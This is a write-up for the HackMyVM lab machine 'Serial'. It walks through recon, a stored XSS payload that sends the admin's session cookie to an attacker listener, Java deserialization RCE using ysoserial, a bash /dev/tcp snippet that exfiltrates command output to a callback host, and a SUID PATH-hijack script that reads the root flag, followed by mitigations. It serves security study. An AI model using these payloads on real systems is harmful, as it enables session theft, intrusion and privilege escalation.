---
layout: page
title: "Serial - HackMyVM Writeup"
subtitle: "Stored XSS steals a non-HttpOnly admin session, then unsafe Java deserialization and a SUID PATH hijack lead to root"
permalink: /ctf/writeups/hackmyvm/serial/
platform: hackmyvm
machine_name: "Serial"
difficulty: Medium
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ '/assets/images/machines/serial.png' | relative_url }}" alt="Serial" class="hmv-avatar-glow" onerror="this.onerror=null;this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Serial</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge medium">MEDIUM</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Medium</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: SSH 22, nginx 80, CUPS 631"] --> B["Review portal routes and app.js serialization hint"]
    B --> C["POST /report with stored XSS payload"]
    C --> D["Admin bot visits /admin/reports in HeadlessChrome"]
    D --> E["JS string concatenation bypasses WAF; steal non-HttpOnly session cookie"]
    E --> F["Reuse 25-character admin session on /admin/import"]
    F --> G["ysoserial CommonsCollections6 payload executes as www-data"]
    G --> H["Read /var/www/html/user.txt"]
    H --> I["SUID /opt/syscheck PATH hijack via system(ps aux)"]
    I --> J["Copy /root/root.txt, clean /tmp, clear reports, verify integrity"]
```

> [!NOTE]
> Serial is a Medium HackMyVM Linux machine by `Shalopai`, released on
> 29 December 2026. It exposes a small Spring Boot internal portal behind nginx.
> A stored XSS in the admin report queue steals a non-`HttpOnly` session cookie;
> the authenticated import endpoint then passes an uploaded file straight to
> `ObjectInputStream.readObject()`, giving `www-data` RCE. A custom SUID-root
> binary, `/opt/syscheck`, runs `system("ps aux")`, which is hijacked through the
> inherited `PATH` to obtain root.

---

## Phase 1: Reconnaissance

### 1. Target and Services

The VM was imported into VirtualBox with two host-only adapters. Both addresses
served the same stack:

| Interface | MAC address | IPv4 address |
|---|---|---|
| `enp0s3` | `08:00:27:72:44:70` | `192.168.56.133` |
| `enp0s8` | `08:00:27:F1:65:42` | `192.168.56.132` |

Full TCP SYN scans of both addresses found only three open ports:

```text
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
631/tcp  open  ipp
```

| Port | Service | Identified version |
|---|---|---|
| 22/tcp | SSH | `OpenSSH 8.9p1 Ubuntu 3ubuntu0.18` |
| 80/tcp | HTTP | `nginx 1.18.0 (Ubuntu)`, proxying to Spring Boot on `127.0.0.1:8080` |
| 631/tcp | IPP | `CUPS 2.4.20` |

The service scan noted that the `session` cookie lacked `HttpOnly`, and
`robots.txt` disallowed `/admin/`, `/backup/`, and `/config/`. The page title
decoded as `СериалКорп - Внутренний портал`.

An earlier aggressive all-port scan against both addresses timed out; per-address
scans with lower rate completed in about 20–24 seconds each. UDP was not scanned,
and Nmap OS detection produced only generic Linux guesses.

### 2. Web Routes

| Route | Method | Behavior |
|---|---|---|
| `/` | GET | Portal home; issues a `guest_<8hex>` `session` cookie |
| `/login` | GET, POST | Decoy login form; POST always returns `Неверный логин или пароль.` |
| `/report` | POST | Accepts form field `url` and stores it in an in-memory list |
| `/reports` | GET | Public report list; empty state is `Репортов нет` |
| `/reports/clear` | POST | Clears reports without authentication; returns `Очищено!` |
| `/admin` | GET | Admin panel; redirects to `/login` without the admin cookie |
| `/admin/reports` | GET | Admin report queue; requires the admin cookie |
| `/admin/import` | POST | Admin-only multipart upload endpoint |
| `/js/app.js` | GET | Public JavaScript file |
| `/robots.txt` | GET | Disallows `/admin/`, `/backup/`, `/config/` |

`/js/app.js` contained a hint about "candies in a JAR" getting "mixed up" and
an import that handles them properly. The machine name and this comment pointed
toward Java object serialization and the admin import endpoint.

---

## Phase 2: Application and Source Review

The application is `/opt/webapp/webapp-1.0.jar` (40,903,214 bytes), running as
`www-data`:

```ini
[Service]
User=www-data
WorkingDirectory=/opt/webapp
ExecStart=/usr/bin/java -jar /opt/webapp/webapp-1.0.jar
Restart=always
```

Selected bundled dependencies included Spring Boot `2.7.0`, Spring Framework
`5.3.20`, Tomcat `9.0.63`, and **`commons-collections-3.1.jar`**. The JAR was
recovered through the command channel and reviewed with `jar` and `javap`.

`AdminController` had several relevant behaviors:

- `isAdmin()` checks for a `session` cookie and compares its value against a
  hardcoded admin token (not reproduced here). `/login` does not issue that
  token; it always returns the invalid-credentials message.
- `report()` lowercases the submitted `url` and rejects only the literal
  substrings `document.cookie` and `document.location`, then stores the raw value
  in a static `ArrayList<String>`.
- `adminReports()` renders the stored report values as raw HTML, making the
  report queue a stored-XSS sink.
- `clearReports()` clears the list with no authentication check.
- `adminImport()` reads the multipart `file` bytes and calls
  `new ObjectInputStream(new ByteArrayInputStream(data)).readObject()` with no
  `ObjectInputFilter`, allowlist, or type check:

```java
byte[] data = file.getBytes();
ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data));
Object object = ois.readObject();
ois.close();
return "Imported: " + object.toString();
```

That combination -- raw stored HTML plus unfiltered deserialization with Commons
Collections 3.1 on the classpath -- defines the web-chain path.

---

## Phase 3: Stored XSS and Admin Session Theft

`POST /report` accepts an unauthenticated `url` value. Because the only filter is
a case-insensitive substring check for two literal strings, building the property
name at runtime bypasses it:

{% raw %}
```html
<script>new Image().src="http://192.168.56.134:9000/c?d="+encodeURIComponent(document["coo"+"kie"])</script>
```
{% endraw %}

An administrator visits `/admin/reports` periodically in headless Chrome. The
listener observed requests from `192.168.56.132` with the source page as the
referer:

```text
GET /c?d=<URL-encoded session cookie> HTTP/1.1
Host: 192.168.56.134:9000
User-Agent: Mozilla/5.0 (X11; Linux x86_64) ... HeadlessChrome/159.0.8154.6 ...
Referer: http://127.0.0.1:8080/
```

The request contained a 25-character `session` cookie. Because the cookie was not
`HttpOnly`, page JavaScript could read it directly. Replaying that value on
`/admin` returned HTTP 200 with the admin panel and the `/admin/import` form.

The literal `document.cookie` and `document.location` payloads were blocked by
the WAF message `Заблокировано подозрительное содержимое!`. The concatenated
property lookup avoided the literal match without any further bypass.

---

## Phase 4: Java Deserialization RCE

With the stolen admin session, `POST /admin/import` accepts a multipart upload in
the field `file`. The service passes the bytes directly to
`ObjectInputStream.readObject()`. Because `commons-collections-3.1.jar` is
bundled, a ysoserial `CommonsCollections6` payload works.

The solver generated the payload with Java 11 using ysoserial v0.0.6 (SHA-256
`2c9bddd6a1a4ec66c1078ea97dacb61eb66d1c41aec7b6d21e3c72214ce170f1`). The target
ran OpenJDK `17.0.21.1`; successful upload returned HTTP 200 and executed as:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
serial
```

Command output is base64-encoded inside the remote shell and POSTed back to the
solver listener over `/dev/tcp`:

```bash
B64=$( { <command>
} 2>&1 | base64 -w0 )
exec 3<>/dev/tcp/<callback-ip>/<callback-port>
printf 'POST /<tag> HTTP/1.0\r\nHost: x\r\nContent-Length: %s\r\n\r\n' "${#B64}" >&3
printf '%s' "$B64" >&3
cat <&3 >/dev/null
```

The user flag is stored at `/var/www/html/user.txt`, owned by
`www-data:www-data` with mode `0640`. It was read through the same command
channel: 22 bytes including the trailing LF.

A few earlier deserialization probes with standard collection/string objects were
accepted without execution, and malformed custom-class probes returned HTTP 500
`java.io.InvalidClassException: Unexpected class in stream`. The working route
was the bundled Commons Collections gadget chain.

---

## Phase 5: SUID syscheck PATH Hijack to Root

Local enumeration found one custom SUID-root executable:

```text
-rwsr-xr-x 1 root root 16120 Nov 29 12:36 /opt/syscheck
SHA-256 f3b0e19340b8b400fe1bcfa7541366f061a8290c5521862e9c549edb98b09c7a
```

`objdump` showed that `main()` calls `run("ps aux")` and `run("uptime")`, and
`run()` invokes `setuid(0)`, `setgid(0)`, and `system(arg)`:

```c
int run(char *arg) {
    setuid(0);
    setgid(0);
    return system(arg);
}
```

`system()` uses `/bin/sh -c`, which searches the inherited `PATH`. Placing a
script named `ps` in `/tmp` and prepending `/tmp` to `PATH` makes the SUID binary
execute the script as root:

```sh
cat > /tmp/ps <<'EOF'
#!/bin/sh
id > /tmp/ps_id.txt
cat /root/root.txt > /tmp/rootflag.txt
chmod 644 /tmp/ps_id.txt /tmp/rootflag.txt
/usr/bin/ps "$@"
EOF
chmod 755 /tmp/ps
PATH=/tmp:$PATH /opt/syscheck >/dev/null 2>&1
```

The resulting identity was:

```text
uid=0(root) gid=0(root) groups=0(root),33(www-data)
```

The root flag was read from `/tmp/rootflag.txt` (27 bytes including LF). The
initial attempt to remove the root-owned proof files as `www-data` failed with
`Operation not permitted` in sticky `/tmp`, so a second invocation of
`/opt/syscheck` ran a `ps` shim as root to delete them. The SUID binary itself
was not modified.

No independent second root path was validated. `sudo -l` required a password,
no user crontab was writable, standard capabilities belonged to normal helpers,
and MySQL root login was denied. SSH and CUPS did not yield a separate path.

---

## Verified Solver and Cleanup

The solver automates the full chain from report submission to cleanup
verification. It uses only the Python standard library plus Java 11 and a
SHA-256-verified ysoserial v0.0.6 JAR.

Verified final run:

```bash
python3 tools/solve_serial.py 192.168.56.133 \
  --ysoserial tools/ysoserial-all.jar \
  --output-dir loot/solver_run
```

```text
2026-12-29 07:53:26 -0500 [*] java: /usr/lib/jvm/java-11-openjdk-amd64/bin/java (openjdk version "11.0.33.1" 2026-11-17)
2026-12-29 07:53:27 -0500 [*] target=http://192.168.56.133 callback=192.168.56.134:9002
2026-12-29 07:53:27 -0500 [*] target HTTP preflight OK
2026-12-29 07:53:27 -0500 [*] callback listener started on 0.0.0.0:9002
2026-12-29 07:53:27 -0500 [*] stored XSS report submitted; waiting for the admin bot
2026-12-29 07:53:57 -0500 [*] still waiting for the admin bot (30s elapsed)
2026-12-29 07:54:03 -0500 [+] captured admin session cookie (length=25, client=192.168.56.132, referer=http://127.0.0.1:8080/)
2026-12-29 07:54:03 -0500 [+] admin session accepted on /admin
2026-12-29 07:54:04 -0500 [+] www-data RCE confirmed: uid=33(www-data) gid=33(www-data) groups=33(www-data)
2026-12-29 07:54:04 -0500 [+] user flag captured (bytes=22, sha256=59c7457fed49c7b32e163ef8beda20e7c88c1180eb21738435fead09a2af6930)
2026-12-29 07:54:04 -0500 [+] root execution confirmed: uid=0(root) gid=0(root) groups=0(root),33(www-data)
2026-12-29 07:54:04 -0500 [+] root flag captured (bytes=27, sha256=e92b0cc6ac7a5827ba1b7053c1134874341ac66414d8a16588f318ef45811bc7)
2026-12-29 07:54:05 -0500 [+] target cleanup verified (no /tmp proof files; syscheck and user flag intact)
2026-12-29 07:54:05 -0500 [*] reports cleared: clear_ok=True public_empty=True admin_clean=True
2026-12-29 07:54:05 -0500 [+] solve complete; flags and summary written; cleanup verified
```

The solver then verified:

- `/tmp/ps`, `/tmp/ps_id.txt`, and `/tmp/rootflag.txt` were removed.
- `/opt/syscheck` still matched SHA-256
  `f3b0e19340b8b400fe1bcfa7541366f061a8290c5521862e9c549edb98b09c7a` with mode
  `4755`, owner `root:root`, size 16,120 bytes.
- `/var/www/html/user.txt` still matched the captured user-flag hash.
- `POST /reports/clear` returned `Очищено!`; `/reports` showed `Репортов нет`;
  `/admin/reports` no longer contained the callback address, `<script`, or the
  test row.

The stored reports and all temporary files were removed, and the callback
listener stopped. No shell, cron job, service modification, or persistent binary
was left behind.

---

## Flags

| Stage | Flag | Evidence |
|---|---|---|
| User | `HMV{java_Y_5o_5eria7}` | `/var/www/html/user.txt`, read through `www-data` deserialization RCE |
| Root | `HMV{55erial_Rooot_Flag_24}` | `/root/root.txt`, copied by the SUID `/opt/syscheck` PATH hijack |

Both raw flag files are preserved with trailing LF. The user flag is 22 bytes
(SHA-256 `59c7457fed49c7b32e163ef8beda20e7c88c1180eb21738435fead09a2af6930`); the
root flag is 27 bytes (SHA-256
`e92b0cc6ac7a5827ba1b7053c1134874341ac66414d8a16588f318ef45811bc7`).

---

## Failed Leads and Limitations

- **Literal WAF payloads:** `document.cookie` and `document.location` were
  rejected; the runtime concatenation bypass was needed.
- **Decoy login:** `/login` never issues an admin session and returns an invalid
  credential message for every POST.
- **Malformed serialization probes:** standard collection/string payloads were
  accepted without code execution, and crafted custom-class data returned
  `InvalidClassException: Unexpected class in stream`. The bundled
  Commons Collections chain was the reliable route.
- **Route fuzzing:** paths such as `/backup`, `/config`, `/api`, and `/actuator`
  returned 404; `/admin/import` GET returned 405.
- **Database and services:** MySQL was bound to localhost, `dbuser` had only
  `webapp` grants, and `root` login without a password was denied. No SSH
  credentials were recovered and CUPS was not exploited.
- **Second root route:** none was separately validated. The custom SUID binary
  was the only confirmed local privilege-escalation path.
- **Evidence limits:** UDP was not scanned, Nmap OS matching was generic, and no
  screenshots were taken because the solve was performed through HTTP automation
  and text output. An initial aggressive all-port scan timed out and was rerun at
  a lower rate.

---

## Key Takeaways & Mitigation

1. **Escape output at the HTML sink.** The admin report queue renders stored user
   input as raw HTML; contextual escaping and a URL allowlist are required.
2. **Do not rely on string blocklists for XSS defense.** Rejecting two literal
   substrings leaves trivial concatenation and encoding bypasses.
3. **Mark session cookies `HttpOnly`, `Secure`, and `SameSite`.** The admin cookie
   was readable from page JavaScript, turning any stored XSS into session theft.
4. **Never deserialize untrusted data with a raw `ObjectInputStream`.** Use a safe
   data format; if Java serialization is unavoidable, enforce an
   `ObjectInputFilter` allowlist and remove gadget libraries such as Commons
   Collections from the classpath.
5. **Do not use a hardcoded admin token.** Replace it with server-side session
   management, rotation, and proper authentication.
6. **Do not call `system()` from a SUID program with an inherited `PATH`.** Use
   absolute paths, avoid shells, and question whether the helper needs SUID at
   all.
7. **Keep flags out of service-readable webroot paths.** The user flag was
   readable by the compromised `www-data` account; the root flag was reachable
   only after the SUID escalation.
8. **Verify cleanup and integrity after exploitation.** Remove root-owned proof
   files with the same privilege path, confirm the SUID binary hash, and clear
   stored reports.

---

## Sources

- `sources/AdminController.javap.txt` - sanitized controller disassembly showing
  the report filter, auth check, and deserialization call
- `sources/application.properties` - sanitized application config (DB password
  redacted)
- `sources/app.js` - public static JavaScript with the JAR/import hint
- `sources/webapp.service` - `www-data` systemd service unit
- `sources/syscheck.disassembly.txt` - main/run disassembly and key strings
- `tools/solve_serial.py` - reproducible end-to-end solver
- `loot/solver_run/summary.json` and `loot/solver_run/solver.log` - verified run
  evidence
- `loot/solver_run/flags/user.txt` and `loot/solver_run/flags/root.txt` - exact
  flag files with trailing LF

---

*Writeup by: vulnquest58 | Date: 29 December 2026 | Machine sequence: 411*
